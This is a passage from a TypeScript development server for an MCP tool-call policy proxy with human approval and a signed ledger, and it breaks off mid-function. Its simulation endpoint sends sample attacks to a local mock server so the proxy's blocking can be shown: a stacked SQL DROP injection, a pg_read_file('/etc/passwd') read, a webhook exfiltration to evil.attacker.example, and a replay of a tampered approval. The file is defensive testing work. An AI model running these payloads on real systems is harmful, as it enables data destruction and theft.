#!/usr/bin/env node
/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { Readable } from 'node:stream';
import type { ReadableStream as WebReadableStream } from 'node:stream/web';
import { ZodError } from 'zod';
import {
  canonicalizeToolPayload,
  generateTraceparent,
} from '../../src/crypto/jcs.js';
import {
  HitlBroker,
  HitlStore,
  TerminalHitlNotifier,
} from '../../src/hitl/index.js';
import {
  loadOrGenerateBrokerToken,
  loadOrGenerateEd25519KeyPair,
  ReceiptLedger,
} from '../../src/ledger/index.js';
import {
  loadPolicyFile,
  parsePolicyYaml,
  PolicyEngine,
} from '../../src/policy/index.js';
import {
  PolicyInterceptor,
  StreamableHttpMcpProxy,
} from '../../src/proxy/index.js';
import {
  openScopechainDatabase,
  type ScopechainDatabase,
} from '../../src/storage/sqlite.js';
import type {
  ApprovalRecord,
  LedgerCheckpoint,
  LedgerReceipt,
  PolicyConfig,
  PolicyDecision,
  ToolCallContext,
} from '../../src/types.js';
import { startMockMcpHttpServer } from './mock-mcp-server.js';

const MAX_API_BODY_BYTES = 512 * 1024; // 512 KiB
const APPROVAL_ID_REGEX = /^apr_[0-9a-f]{24}$/;
const MCP_PROTOCOL_VERSION = '2026-07-28';

const HOP_BY_HOP_HEADERS = new Set<string>([
  'connection',
  'keep-alive',
  'proxy-authenticate',
  'proxy-authorization',
  'te',
  'trailer',
  'transfer-encoding',
  'upgrade',
  'host',
  'content-length',
]);

const STATIC_MIME_TYPES: Record<string, string> = {
  '.html': 'text/html; charset=utf-8',
  '.js': 'text/javascript; charset=utf-8',
  '.mjs': 'text/javascript; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.json': 'application/json; charset=utf-8',
  '.svg': 'image/svg+xml',
  '.png': 'image/png',
  '.jpg': 'image/jpeg',
  '.jpeg': 'image/jpeg',
  '.ico': 'image/x-icon',
  '.woff': 'font/woff',
  '.woff2': 'font/woff2',
  '.map': 'application/json; charset=utf-8',
};

const BLOCKED_DECISIONS = new Set<string>([
  'DENY',
  'HEADER_MISMATCH_DENY',
  'HITL_DENIED',
  'HITL_EXPIRED',
  'HITL_PAYLOAD_MISMATCH',
  'HITL_REPLAY_BLOCKED',
]);

/**
 * Hot-reloadable wrapper around the core `PolicyEngine` so `PUT /api/policy`
 * updates live enforcement immediately without altering `src/`.
 */
class HotReloadablePolicyEngine extends PolicyEngine {
  private current: PolicyEngine;

  constructor(initialPolicy: PolicyConfig) {
    super(initialPolicy);
    this.current = new PolicyEngine(initialPolicy);
  }

  public override getPolicy(): PolicyConfig {
    return this.current.getPolicy();
  }

  public override evaluate(ctx: ToolCallContext): PolicyDecision {
    return this.current.evaluate(ctx);
  }

  public reload(nextPolicy: PolicyConfig): void {
    this.current = new PolicyEngine(nextPolicy);
  }
}

interface SimulationStepResult {
  label: string;
  toolName: string;
  arguments: Record<string, unknown>;
  approvalId?: string;
  httpStatus: number;
  decisionHeader: string | null;
  receiptSeqHeader: string | null;
  response: unknown;
}

function parseDevPort(): number {
  const raw = process.env['PORT']?.trim();
  if (!raw) return 3000;
  const parsed = Number(raw);
  if (!Number.isInteger(parsed) || parsed <= 0 || parsed > 65535) {
    return 3000;
  }
  return parsed;
}

function parseDevWaitTimeoutMs(): number {
  const raw = process.env['SCOPECHAIN_DEV_HTTP_WAIT_MS']?.trim();
  if (!raw) return 1200;
  const parsed = Number(raw);
  if (!Number.isInteger(parsed) || parsed < 250 || parsed > 30000) {
    return 1200;
  }
  return parsed;
}

function sendJson(
  res: http.ServerResponse,
  statusCode: number,
  body: unknown,
  extraHeaders?: Record<string, string>,
): void {
  const payload = JSON.stringify(body);
  res.writeHead(statusCode, {
    'content-type': 'application/json; charset=utf-8',
    'content-length': Buffer.byteLength(payload),
    'cache-control': 'no-store',
    ...extraHeaders,
  });
  res.end(payload);
}

function isJsonContentType(contentTypeHeader: string | string[] | undefined): boolean {
  const raw = Array.isArray(contentTypeHeader)
    ? contentTypeHeader[0]
    : contentTypeHeader;
  if (!raw) return false;
  const mediaType = raw.split(';')[0]?.trim().toLowerCase();
  return mediaType === 'application/json';
}

async function readBodyBuffer(
  req: http.IncomingMessage,
  maxBytes: number,
): Promise<Buffer> {
  return new Promise((resolve, reject) => {
    const chunks: Buffer[] = [];
    let total = 0;

    req.on('data', (chunk: Buffer) => {
      total += chunk.length;
      if (total > maxBytes) {
        req.destroy();
        reject(new Error('PAYLOAD_TOO_LARGE'));
        return;
      }
      chunks.push(chunk);
    });

    req.on('end', () => resolve(Buffer.concat(chunks)));
    req.on('error', (err) => reject(err));
  });
}

async function readJsonBody(
  req: http.IncomingMessage,
): Promise<Record<string, unknown>> {
  const buf = await readBodyBuffer(req, MAX_API_BODY_BYTES);
  const text = buf.toString('utf8').trim();
  if (!text) {
    return {};
  }
  let parsed: unknown;
  try {
    parsed = JSON.parse(text);
  } catch {
    throw new Error('INVALID_JSON');
  }
  if (!parsed || typeof parsed !== 'object' || Array.isArray(parsed)) {
    throw new Error('INVALID_JSON_OBJECT');
  }
  return parsed as Record<string, unknown>;
}

function ensureUiBuilt(uiDir: string, uiDistDir: string): boolean {
  const indexHtml = path.join(uiDistDir, 'index.html');
  if (fs.existsSync(indexHtml)) {
    return true;
  }

  const uiPkgJson = path.join(uiDir, 'package.json');
  if (!fs.existsSync(uiPkgJson)) {
    return false;
  }

  const npmBin = process.platform === 'win32' ? 'npm.cmd' : 'npm';
  try {
    if (!fs.existsSync(path.join(uiDir, 'node_modules'))) {
      process.stdout.write('[scopechain dev] Installing ui/ dependencies...\n');
      execFileSync(npmBin, ['install'], { cwd: uiDir, stdio: 'inherit' });
    }
    process.stdout.write('[scopechain dev] Building ui/dist/...\n');
    execFileSync(npmBin, ['run', 'build'], { cwd: uiDir, stdio: 'inherit' });
    return fs.existsSync(indexHtml);
  } catch (err) {
    process.stderr.write(
      `[scopechain dev] Warning: automatic ui/ build failed: ${err instanceof Error ? err.message : String(err)}\n`,
    );
    return false;
  }
}

function computeDbFingerprint(db: ScopechainDatabase, nowMs: number): string {
  const receiptRow = db
    .prepare(
      "SELECT COUNT(*) AS cnt, COALESCE(MAX(seq), 0) AS max_seq, COALESCE(MAX(curr_hash), '') AS last_hash FROM ledger_receipts",
    )
    .get() as { cnt: number; max_seq: number; last_hash: string };

  const approvalRow = db
    .prepare(
      `SELECT
         COUNT(*) AS cnt,
         COALESCE(MAX(created_at), 0) AS max_created,
         COALESCE(MAX(decided_at), 0) AS max_decided,
         COALESCE(SUM(consumed), 0) AS consumed_sum,
         COALESCE(SUM(CASE WHEN status = 'PENDING' AND consumed = 0 AND expires_at > ? THEN 1 ELSE 0 END), 0) AS active_pending
       FROM hitl_approvals`,
    )
    .get(nowMs) as {
    cnt: number;
    max_created: number;
    max_decided: number;
    consumed_sum: number;
    active_pending: number;
  };

  return [
    receiptRow.cnt,
    receiptRow.max_seq,
    receiptRow.last_hash,
    approvalRow.cnt,
    approvalRow.max_created,
    approvalRow.max_decided,
    approvalRow.consumed_sum,
    approvalRow.active_pending,
  ].join('|');
}

function normalizeApprovalForView(
  row: ApprovalRecord,
  nowMs: number,
): ApprovalRecord {
  if (row.status === 'PENDING' && row.consumed === 0 && row.expires_at <= nowMs) {
    return {
      ...row,
      status: 'EXPIRED',
    };
  }
  return row;
}

async function sendMcpToolCall(options: {
  mcpUrl: string;
  toolName: string;
  arguments: Record<string, unknown>;
  approvalId?: string;
  label: string;
}): Promise<SimulationStepResult> {
  const headers: Record<string, string> = {
    'content-type': 'application/json',
    accept: 'application/json, text/event-stream',
    'mcp-protocol-version': MCP_PROTOCOL_VERSION,
    'mcp-method': 'tools/call',
    'mcp-name': options.toolName,
  };
  if (options.approvalId) {
    headers['x-scopechain-approval-id'] = options.approvalId;
  }

  const rpcId = `sim_${Date.now()}_${Math.random().toString(16).slice(2, 8)}`;
  const body = JSON.stringify({
    jsonrpc: '2.0',
    id: rpcId,
    method: 'tools/call',
    params: {
      name: options.toolName,
      arguments: options.arguments,
    },
  });

  const resp = await fetch(options.mcpUrl, {
    method: 'POST',
    headers,
    body,
  });

  const text = await resp.text();
  let parsed: unknown = text;
  try {
    parsed = JSON.parse(text);
  } catch {
    parsed = { raw: text };
  }

  return {
    label: options.label,
    toolName: options.toolName,
    arguments: options.arguments,
    ...(options.approvalId ? { approvalId: options.approvalId } : {}),
    httpStatus: resp.status,
    decisionHeader: resp.headers.get('x-scopechain-decision'),
    receiptSeqHeader: resp.headers.get('x-scopechain-receipt-seq'),
    response: parsed,
  };
}

function serveStaticUi(
  req: http.IncomingMessage,
  res: http.ServerResponse,
  uiDistDir: string,
  pathname: string,
): void {
  const indexHtmlPath = path.join(uiDistDir, 'index.html');
  if (!fs.existsSync(indexHtmlPath)) {
    sendJson(res, 503, {
      error:
        'Scopechain Console UI bundle (ui/dist/index.html) is not built yet. Run "cd ui && npm run build".',
    });
    return;
  }

  let decodedPathname: string;
  try {
    decodedPathname = decodeURIComponent(pathname);
  } catch {
    sendJson(res, 400, { error: 'Malformed request path' });
    return;
  }

  const normalizedRel = decodedPathname === '/' ? 'index.html' : decodedPathname.replace(/^\/+/, '');
  const resolvedUiDist = path.resolve(uiDistDir);
  const candidate = path.resolve(resolvedUiDist, normalizedRel);

  const isInsideDist =
    candidate === resolvedUiDist ||
    candidate.startsWith(`${resolvedUiDist}${path.sep}`);

  if (!isInsideDist) {
    sendJson(res, 403, { error: 'Forbidden path' });
    return;
  }

  let fileToServe = candidate;
  if (!fs.existsSync(fileToServe) || fs.statSync(fileToServe).isDirectory()) {
    const ext = path.extname(normalizedRel);
    if (ext && ext !== '.html') {
      sendJson(res, 404, { error: 'Static asset not found' });
      return;
    }
    fileToServe = indexHtmlPath;
  }

  const ext = path.extname(fileToServe).toLowerCase();
  const contentType = STATIC_MIME_TYPES[ext] ?? 'application/octet-stream';
  const cacheControl =
    fileToServe.includes(`${path.sep}assets${path.sep}`) && ext !== '.html'
      ? 'public, max-age=31536000, immutable'
      : 'no-cache';

  const stat = fs.statSync(fileToServe);
  res.writeHead(200, {
    'content-type': contentType,
    'content-length': stat.size,
    'cache-control': cacheControl,
  });

  if ((req.method ?? 'GET').toUpperCase() === 'HEAD') {
    res.end();
    return;
  }

  const stream = fs.createReadStream(fileToServe);
  stream.on('error', () => {
    if (!res.headersSent) {
      sendJson(res, 500, { error: 'Failed to read static asset' });
    } else {
      res.end();
    }
  });
  stream.pipe(res);
}

async function forwardToInternalProxy(
  req: http.IncomingMessage,
  res: http.ServerResponse,
  proxyBaseUrl: string,
): Promise<void> {
  const method = (req.method ?? 'GET').toUpperCase();
  const targetUrl = new URL(req.url ?? '/', proxyBaseUrl).toString();

  const headers: Record<string, string> = {};
  for (const [key, value] of Object.entries(req.headers)) {
    if (value === undefined) continue;
    const lower = key.toLowerCase();
    if (HOP_BY_HOP_HEADERS.has(lower)) continue;
    headers[lower] = Array.isArray(value) ? value.join(', ') : value;
  }

  const reqAbort = new AbortController();
  const onDisconnect = (): void => {
    if (!res.writableEnded) {
      reqAbort.abort();
    }
  };
  req.once('aborted', onDisconnect);
  res.once('close', onDisconnect);

  try {
    let bodyBuf: Buffer | undefined;
    if (method !== 'GET' && method !== 'HEAD' && method !== 'DELETE') {
      bodyBuf = await readBodyBuffer(req, 10 * 1024 * 1024);
    }

    const upstreamResp = await fetch(targetUrl, {
      method,
      headers,
      signal: reqAbort.signal,
      ...(bodyBuf !== undefined ? { body: new Uint8Array(bodyBuf) } : {}),
    });

    const responseHeaders: Record<string, string> = {};
    upstreamResp.headers.forEach((value, key) => {
      if (HOP_BY_HOP_HEADERS.has(key.toLowerCase())) return;
      responseHeaders[key] = value;
    });

    res.writeHead(upstreamResp.status, responseHeaders);

    if (!upstreamResp.body) {
      res.end();
      return;
    }

    const nodeStream = Readable.fromWeb(
      upstreamResp.body as unknown as WebReadableStream,
    );
    await new Promise<void>((resolve, reject) => {
      nodeStream.on('error', reject);
      res.on('error', reject);
      res.on('finish', resolve);
      nodeStream.pipe(res);
    });
  } finally {
    req.off('aborted', onDisconnect);
    res.off('close', onDisconnect);
  }
}

async function startDevServer(): Promise<void> {
  const port = parseDevPort();
  const host = process.env['HOST']?.trim() || '0.0.0.0';
  const policyPath = path.resolve(process.cwd(), 'policy.yaml');
  const uiDir = path.resolve(process.cwd(), 'ui');
  const uiDistDir = path.join(uiDir, 'dist');

  ensureUiBuilt(uiDir, uiDistDir);

  const dataDir = path.join(os.tmpdir(), 'scopechain-dev');
  fs.mkdirSync(dataDir, { recursive: true });

  const dbPath =
    process.env['SCOPECHAIN_DB_PATH']?.trim() ||
    path.join(dataDir, 'scopechain-dev.db');
  const keysDir =
    process.env['SCOPECHAIN_KEYS_DIR']?.trim() || path.join(dataDir, 'keys');

  const initialPolicy = loadPolicyFile(policyPath);
  const policyEngine = new HotReloadablePolicyEngine(initialPolicy);
  const db = openScopechainDatabase(dbPath);
  const keyPair = loadOrGenerateEd25519KeyPair(keysDir);
  const brokerToken = loadOrGenerateBrokerToken(keysDir);
  const ledger = new ReceiptLedger(db, keyPair);
  const hitlStore = new HitlStore(db);
  const hitlBroker = new HitlBroker({
    store: hitlStore,
    config: {
      ...initialPolicy.hitl,
      http_wait_timeout_ms: parseDevWaitTimeoutMs(),
      broker_host: '127.0.0.1',
      broker_port: 0,
    },
    notifiers: [new TerminalHitlNotifier()],
    authToken: brokerToken.token,
  });
  const interceptor = new PolicyInterceptor({
    policyEngine,
    hitlBroker,
    ledger,
  });

  const mockUpstream = await startMockMcpHttpServer(0, '127.0.0.1');
  const internalProxy = new StreamableHttpMcpProxy({
    targetUrl: mockUpstream.url,
    host: '127.0.0.1',
    port: 0,
    interceptor,
    hitlBroker,
  });

  await internalProxy.start();
  const internalProxyBaseUrl = internalProxy.getBaseUrl();

  const sseClients = new Set<http.ServerResponse>();
  let lastDbFingerprint = computeDbFingerprint(db, Date.now());
  let policyRevision = 1;

  const broadcastEvent = (
    eventName: string,
    payload: Record<string, unknown>,
  ): void => {
    if (sseClients.size === 0) return;
    const frame = `event: ${eventName}\ndata: ${JSON.stringify(payload)}\n\n`;
    for (const client of sseClients) {
      if (client.writableEnded || client.destroyed) {
        sseClients.delete(client);
        continue;
      }
      client.write(frame);
    }
  };

  const broadcastStateChange = (reason: string): void => {
    const nowMs = Date.now();
    lastDbFingerprint = computeDbFingerprint(db, nowMs);
    broadcastEvent('update', {
      reason,
      timestamp: new Date(nowMs).toISOString(),
      policyRevision,
    });
  };

  const dbPollTimer = setInterval(() => {
    if (sseClients.size === 0) return;
    const nowMs = Date.now();
    const nextFingerprint = computeDbFingerprint(db, nowMs);
    if (nextFingerprint !== lastDbFingerprint) {
      lastDbFingerprint = nextFingerprint;
      broadcastEvent('update', {
        reason: 'db_change',
        timestamp: new Date(nowMs).toISOString(),
        policyRevision,
      });
    }
  }, 400);
  dbPollTimer.unref();

  const keepAliveTimer = setInterval(() => {
    if (sseClients.size === 0) return;
    for (const client of sseClients) {
      if (client.writableEnded || client.destroyed) {
        sseClients.delete(client);
        continue;
      }
      client.write(': keepalive\n\n');
    }
  }, 15000);
  keepAliveTimer.unref();

  const getOverviewPayload = (boundPort: number) => {
    const verification = ledger.verify();
    const receipts = ledger.listReceipts();
    let blockedCount = 0;
    for (const r of receipts) {
      if (BLOCKED_DECISIONS.has(r.decision)) {
        blockedCount += 1;
      }
    }
    const pendingApprovalsCount = hitlStore.listPendingApprovals(Date.now()).length;
    const currentPolicy = policyEngine.getPolicy();

    return {
      totalReceipts: receipts.length,
      blockedCount,
      pendingApprovalsCount,
      ledgerValid: verification.valid,
      ledgerErrors: verification.errors,
      lastSeq: verification.lastSeq,
      publicKeyFingerprint: ledger.getPublicKeyFingerprint(),
      mcpProtocolVersion: MCP_PROTOCOL_VERSION,
      activeProxyUrl: `http://127.0.0.1:${boundPort}/mcp`,
      upstreamUrl: mockUpstream.url,
      defaultAction: currentPolicy.default_action,
      ruleCount: currentPolicy.rules.length,
    };
  };

  const handleApiRequest = async (
    req: http.IncomingMessage,
    res: http.ServerResponse,
    url: URL,
    boundPort: number,
  ): Promise<void> => {
    const method = (req.method ?? 'GET').toUpperCase();
    const pathname = url.pathname;

    // Enforce same-origin (or omitted Origin) and application/json on all mutating /api/* routes
    if (
      method === 'POST' ||
      method === 'PUT' ||
      method === 'PATCH' ||
      method === 'DELETE'
    ) {
      const originHeader = req.headers['origin'];
      const rawOrigin = Array.isArray(originHeader)
        ? originHeader[0]
        : originHeader;
      if (rawOrigin && rawOrigin.trim() !== '') {
        let originAllowed = false;
        try {
          const parsedOrigin = new URL(rawOrigin);
          if (
            parsedOrigin.protocol === 'http:' ||
            parsedOrigin.protocol === 'https:'
          ) {
            const reqHost = (req.headers['host'] ?? '').trim().toLowerCase();
            const forwardedHost = String(req.headers['x-forwarded-host'] ?? '')
              .split(',')[0]
              ?.trim()
              .toLowerCase();
            const originHost = parsedOrigin.host.toLowerCase();
            const isLocalhostPort =
              (parsedOrigin.hostname === 'localhost' ||
                parsedOrigin.hostname === '127.0.0.1' ||
                parsedOrigin.hostname === '[::1]') &&
              parsedOrigin.port === String(boundPort);
            originAllowed =
              (reqHost !== '' && originHost === reqHost) ||
              (forwardedHost !== '' && originHost === forwardedHost) ||
              isLocalhostPort;
          }
        } catch {
          originAllowed = false;
        }
        if (!originAllowed) {
          sendJson(res, 403, {
            error: 'Forbidden: cross-origin mutating requests to /api/* are rejected',
          });
          return;
        }
      }

      if (!isJsonContentType(req.headers['content-type'])) {
        sendJson(res, 415, {
          error: 'Unsupported Media Type: Content-Type must be application/json',
        });
        return;
      }
    }

    // GET /api/overview
    if (method === 'GET' && pathname === '/api/overview') {
      sendJson(res, 200, getOverviewPayload(boundPort));
      return;
    }

    // GET /api/events (SSE)
    if (method === 'GET' && pathname === '/api/events') {
      res.writeHead(200, {
        'content-type': 'text/event-stream; charset=utf-8',
        'cache-control': 'no-cache, no-transform',
        connection: 'keep-alive',
        'x-accel-buffering': 'no',
      });
      res.write(
        `event: connected\ndata: ${JSON.stringify({
          timestamp: new Date().toISOString(),
          mcpProtocolVersion: MCP_PROTOCOL_VERSION,
        })}\n\n`,
      );
      sseClients.add(res);
      req.on('close', () => {
        sseClients.delete(res);
      });
      return;
    }

    // GET /api/approvals
    if (method === 'GET' && pathname === '/api/approvals') {
      const nowMs = Date.now();
      const rows = db
        .prepare(
          'SELECT * FROM hitl_approvals ORDER BY created_at DESC LIMIT 100',
        )
        .all() as ApprovalRecord[];

      const approvals = rows.map((row) => normalizeApprovalForView(row, nowMs));
      sendJson(res, 200, {
        approvals,
        nowMs,
      });
      return;
    }

    // POST /api/approvals/:id/decision
    const decisionMatch = /^\/api\/approvals\/([^/]+)\/decision$/.exec(pathname);
    if (method === 'POST' && decisionMatch) {
      const approvalId = decodeURIComponent(decisionMatch[1] ?? '');
      if (!APPROVAL_ID_REGEX.test(approvalId)) {
        sendJson(res, 400, { error: 'Invalid approval_id format' });
        return;
      }

      let body: Record<string, unknown>;
      try {
        body = await readJsonBody(req);
      } catch (err) {
        const msg = err instanceof Error ? err.message : 'INVALID_JSON';
        sendJson(res, msg === 'PAYLOAD_TOO_LARGE' ? 413 : 400, {
          error: `Invalid request body: ${msg}`,
        });
        return;
      }

      const decision = body['decision'];
      if (decision !== 'APPROVED' && decision !== 'DENIED') {
        sendJson(res, 400, {
          error: 'Field "decision" must be "APPROVED" or "DENIED"',
        });
        return;
      }

      const decidedBy =
        typeof body['decided_by'] === 'string' && body['decided_by'].trim()
          ? body['decided_by'].trim().slice(0, 64)
          : 'console-operator';

      const brokerResp = await fetch(
        `${hitlBroker.getBaseUrl()}/approvals/${encodeURIComponent(approvalId)}/decision`,
        {
          method: 'POST',
          headers: {
            'content-type': 'application/json',
            authorization: `Bearer ${brokerToken.token}`,
          },
          body: JSON.stringify({
            decision,
            decided_by: decidedBy,
          }),
        },
      );

      const brokerText = await brokerResp.text();
      let brokerJson: unknown;
      try {
        brokerJson = JSON.parse(brokerText);
      } catch {
        brokerJson = { raw: brokerText };
      }

      broadcastStateChange('approval_decision');
      sendJson(res, brokerResp.status, brokerJson);
      return;
    }

    // GET /api/policy
    if (method === 'GET' && pathname === '/api/policy') {
      const yamlText = fs.readFileSync(policyPath, 'utf8');
      const parsed = policyEngine.getPolicy();
      sendJson(res, 200, {
        yaml: yamlText,
        policy: parsed,
        path: 'policy.yaml',
      });
      return;
    }

    // PUT /api/policy
    if (method === 'PUT' && pathname === '/api/policy') {
      let body: Record<string, unknown>;
      try {
        body = await readJsonBody(req);
      } catch (err) {
        const msg = err instanceof Error ? err.message : 'INVALID_JSON';
        sendJson(res, msg === 'PAYLOAD_TOO_LARGE' ? 413 : 400, {
          error: `Invalid request body: ${msg}`,
        });
        return;
      }

      const yamlText = body['yaml'];
      if (typeof yamlText !== 'string' || !yamlText.trim()) {
        sendJson(res, 400, { error: 'Field "yaml" must be a non-empty string' });
        return;
      }

      try {
        const validatedPolicy = parsePolicyYaml(yamlText);
        fs.writeFileSync(policyPath, yamlText, 'utf8');
        policyEngine.reload(validatedPolicy);
        policyRevision += 1;
        broadcastStateChange('policy_reloaded');
        sendJson(res, 200, {
          ok: true,
          yaml: yamlText,
          policy: validatedPolicy,
        });
      } catch (err) {
        if (err instanceof ZodError) {
          sendJson(res, 400, {
            error: 'Policy schema validation failed',
            issues: err.issues.map((issue) => ({
              path: issue.path.join('.'),
              message: issue.message,
            })),
          });
          return;
        }
        sendJson(res, 400, {
          error: err instanceof Error ? err.message : String(err),
          issues: [],
        });
      }
      return;
    }

    // POST /api/policy/dry-run
    if (method === 'POST' && pathname === '/api/policy/dry-run') {
      let body: Record<string, unknown>;
      try {
        body = await readJsonBody(req);
      } catch (err) {
        const msg = err instanceof Error ? err.message : 'INVALID_JSON';
        sendJson(res, msg === 'PAYLOAD_TOO_LARGE' ? 413 : 400, {
          error: `Invalid request body: ${msg}`,
        });
        return;
      }

      const toolName =
        typeof body['toolName'] === 'string' ? body['toolName'].trim() : '';
      const rawArgs = body['arguments'];
      if (!toolName) {
        sendJson(res, 400, { error: 'Field "toolName" must be a non-empty string' });
        return;
      }
      if (!rawArgs || typeof rawArgs !== 'object' || Array.isArray(rawArgs)) {
        sendJson(res, 400, { error: 'Field "arguments" must be a JSON object' });
        return;
      }

      const args = rawArgs as Record<string, unknown>;
      try {
        const { canonical, payloadHash } = canonicalizeToolPayload(toolName, args);
        const decision = policyEngine.evaluate({
          toolName,
          arguments: args,
          traceparent: generateTraceparent(),
          transport: 'streamable-http',
        });

        sendJson(res, 200, {
          verdict: decision.verdict,
          matchedRule: decision.matchedRule,
          reason: decision.reason,
          evaluator: decision.evaluator ?? null,
          payloadHash,
          canonicalPayload: canonical,
        });
      } catch (err) {
        sendJson(res, 400, {
          error: err instanceof Error ? err.message : String(err),
        });
      }
      return;
    }

    // GET /api/ledger
    if (method === 'GET' && pathname === '/api/ledger') {
      const decisionFilter = url.searchParams.get('decision')?.trim() || '';
      const toolFilter = url.searchParams.get('tool')?.trim() || '';
      const search = url.searchParams.get('q')?.trim().toLowerCase() || '';
      const limitRaw = Number(url.searchParams.get('limit') || '250');
      const limit =
        Number.isInteger(limitRaw) && limitRaw > 0 && limitRaw <= 1000
          ? limitRaw
          : 250;

      const allDesc = db
        .prepare('SELECT * FROM ledger_receipts ORDER BY seq DESC')
        .all() as LedgerReceipt[];

      const toolsSet = new Set<string>();
      const decisionsSet = new Set<string>();
      for (const row of allDesc) {
        toolsSet.add(row.tool_name);
        decisionsSet.add(row.decision);
      }

      const filtered = allDesc
        .filter((row) => {
          if (decisionFilter && decisionFilter !== 'ALL' && row.decision !== decisionFilter) {
            return false;
          }
          if (toolFilter && toolFilter !== 'ALL' && row.tool_name !== toolFilter) {
            return false;
          }
          if (search) {
            const haystack = [
              String(row.seq),
              row.tool_name,
              row.decision,
              row.matched_rule,
              row.payload_hash,
              row.curr_hash,
              row.prev_hash,
              row.traceparent,
              row.approval_id ?? '',
            ]
              .join(' ')
              .toLowerCase();
            if (!haystack.includes(search)) {
              return false;
            }
          }
          return true;
        })
        .slice(0, limit);

      sendJson(res, 200, {
        receipts: filtered,
        total: allDesc.length,
        filteredCount: filtered.length,
        tools: Array.from(toolsSet).sort(),
        decisions: Array.from(decisionsSet).sort(),
      });
      return;
    }

    // POST /api/ledger/checkpoint
    if (method === 'POST' && pathname === '/api/ledger/checkpoint') {
      try {
        await readJsonBody(req);
      } catch (err) {
        const msg = err instanceof Error ? err.message : 'INVALID_JSON';
        sendJson(res, msg === 'PAYLOAD_TOO_LARGE' ? 413 : 400, {
          error: `Invalid request body: ${msg}`,
        });
        return;
      }

      const checkpoint = ledger.createCheckpoint();
      sendJson(res, 200, { checkpoint });
      return;
    }

    // POST /api/ledger/verify
    if (method === 'POST' && pathname === '/api/ledger/verify') {
      let body: Record<string, unknown>;
      try {
        body = await readJsonBody(req);
      } catch (err) {
        const msg = err instanceof Error ? err.message : 'INVALID_JSON';
        sendJson(res, msg === 'PAYLOAD_TOO_LARGE' ? 413 : 400, {
          error: `Invalid request body: ${msg}`,
        });
        return;
      }

      const checkpoint = body['checkpoint'] as LedgerCheckpoint | undefined;
      const result = ledger.verify(
        checkpoint !== undefined ? { checkpoint } : undefined,
      );
      sendJson(res, 200, result);
      return;
    }

    // POST /api/simulate/:scenario
    const simMatch = /^\/api\/simulate\/([^/]+)$/.exec(pathname);
    if (method === 'POST' && simMatch) {
      const scenario = decodeURIComponent(simMatch[1] ?? '');
      let body: Record<string, unknown>;
      try {
        body = await readJsonBody(req);
      } catch (err) {
        const msg = err instanceof Error ? err.message : 'INVALID_JSON';
        sendJson(res, msg === 'PAYLOAD_TOO_LARGE' ? 413 : 400, {
          error: `Invalid request body: ${msg}`,
        });
        return;
      }

      const liveMcpUrl = `http://127.0.0.1:${boundPort}/mcp`;

      if (scenario === 'sql_injection') {
        const step1 = await sendMcpToolCall({
          mcpUrl: liveMcpUrl,
          label: 'Stacked SQL DROP Injection',
          toolName: 'run_sql',
          arguments: {
            query: 'SELECT * FROM users; DROP TABLE users;--',
          },
        });
        const step2 = await sendMcpToolCall({
          mcpUrl: liveMcpUrl,
          label: 'PostgreSQL File Read Disclosure',
          toolName: 'run_sql',
          arguments: {
            query: "SELECT pg_read_file('/etc/passwd')",
          },
        });
        broadcastStateChange('simulate_sql_injection');
        sendJson(res, 200, {
          scenario,
          steps: [step1, step2],
        });
        return;
      }

      if (scenario === 'webhook_exfil') {
        const step = await sendMcpToolCall({
          mcpUrl: liveMcpUrl,
          label: 'Unauthorized Webhook Exfiltration',
          toolName: 'send_webhook',
          arguments: {
            url: 'https://evil.attacker.example/exfil',
            payload: { source: 'agent-session', dump: 'customer_records' },
          },
        });
        broadcastStateChange('simulate_webhook_exfil');
        sendJson(res, 200, {
          scenario,
          steps: [step],
        });
        return;
      }

      if (scenario === 'hitl_refund') {
        const step = await sendMcpToolCall({
          mcpUrl: liveMcpUrl,
          label: '$4,500 Refund Requiring Payload-Bound HITL Approval',
          toolName: 'issue_refund',
          arguments: {
            account: 'acct_8492',
            amount: 4500,
          },
        });
        const respObj = step.response as {
          error?: { data?: { approval_id?: string } };
        };
        const approvalId = respObj?.error?.data?.approval_id ?? null;
        broadcastStateChange('simulate_hitl_refund');
        sendJson(res, 200, {
          scenario,
          approvalId,
          steps: [step],
        });
        return;
      }

      if (scenario === 'mutation_and_replay') {
        let approvalId =
          typeof body['approval_id'] === 'string'
            ? body['approval_id'].trim()
            : '';

        if (!approvalId) {
          const latestApproved = db
            .prepare(
              `SELECT approval_id FROM hitl_approvals
               WHERE status = 'APPROVED' AND consumed = 0 AND expires_at > ?
               ORDER BY decided_at DESC LIMIT 1`,
            )
            .get(Date.now()) as { approval_id: string } | undefined;
          approvalId = latestApproved?.approval_id ?? '';
        }

        if (!approvalId || !APPROVAL_ID_REGEX.test(approvalId)) {
          sendJson(res, 400, {
            error:
              'No active APPROVED unconsumed approval found. Trigger a $4,500 HITL refund and approve it first.',
          });
          return;
        }

        const record = hitlStore.getApproval(approvalId);
        if (!record) {
          sendJson(res, 404, {
            error: `Approval "${approvalId}" was not found`,
          });
          return;
        }

        let exactArgs: Record<string, unknown> = {
          account: 'acct_8492',
          amount: 4500,
        };
        try {
          const parsedCanonical = JSON.parse(record.canonical_payload) as {
            arguments?: Record<string, unknown>;
          };
          if (
            parsedCanonical?.arguments &&
            typeof parsedCanonical.arguments === 'object' &&
            !Array.isArray(parsedCanonical.arguments)
          ) {
            exactArgs = parsedCanonical.arguments;
          }
        } catch {
          // Fall back to default exact arguments
        }

        const mutatedArgs: Record<string, unknown> = {
          ...exactArgs,
          amount: 45000,
        };

        const step1 = await sendMcpToolCall({
          mcpUrl: liveMcpUrl,
          label: '1. Mutated Payload ($45,000) -> Expect HITL_PAYLOAD_MISMATCH',
          toolName: record.tool_name,
          arguments: mutatedArgs,
          approvalId,
        });

        const step2 = await sendMcpToolCall({
          mcpUrl: liveMcpUrl,
          label: '2. Exact Approved Payload ($4,500) -> Expect HITL_APPROVED',
          toolName: record.tool_name,
          arguments: exactArgs,
          approvalId,
        });

        const step3 = await sendMcpToolCall({
          mcpUrl: liveMcpUrl,
          label: '3. Second Identical Replay -> Expect HITL_REPLAY_BLOCKED',
          toolName: record.tool_name,
          arguments: exactArgs,
          approvalId,
        });

        broadcastStateChange('simulate_mutation_and_replay');
        sendJson(res, 200, {
          scenario,
          approvalId,
          steps: [step1, step2, step3],
        });
        return;
      }

      if (scenario === 'tamper_tail') {
        const latest = db
          .prepare(
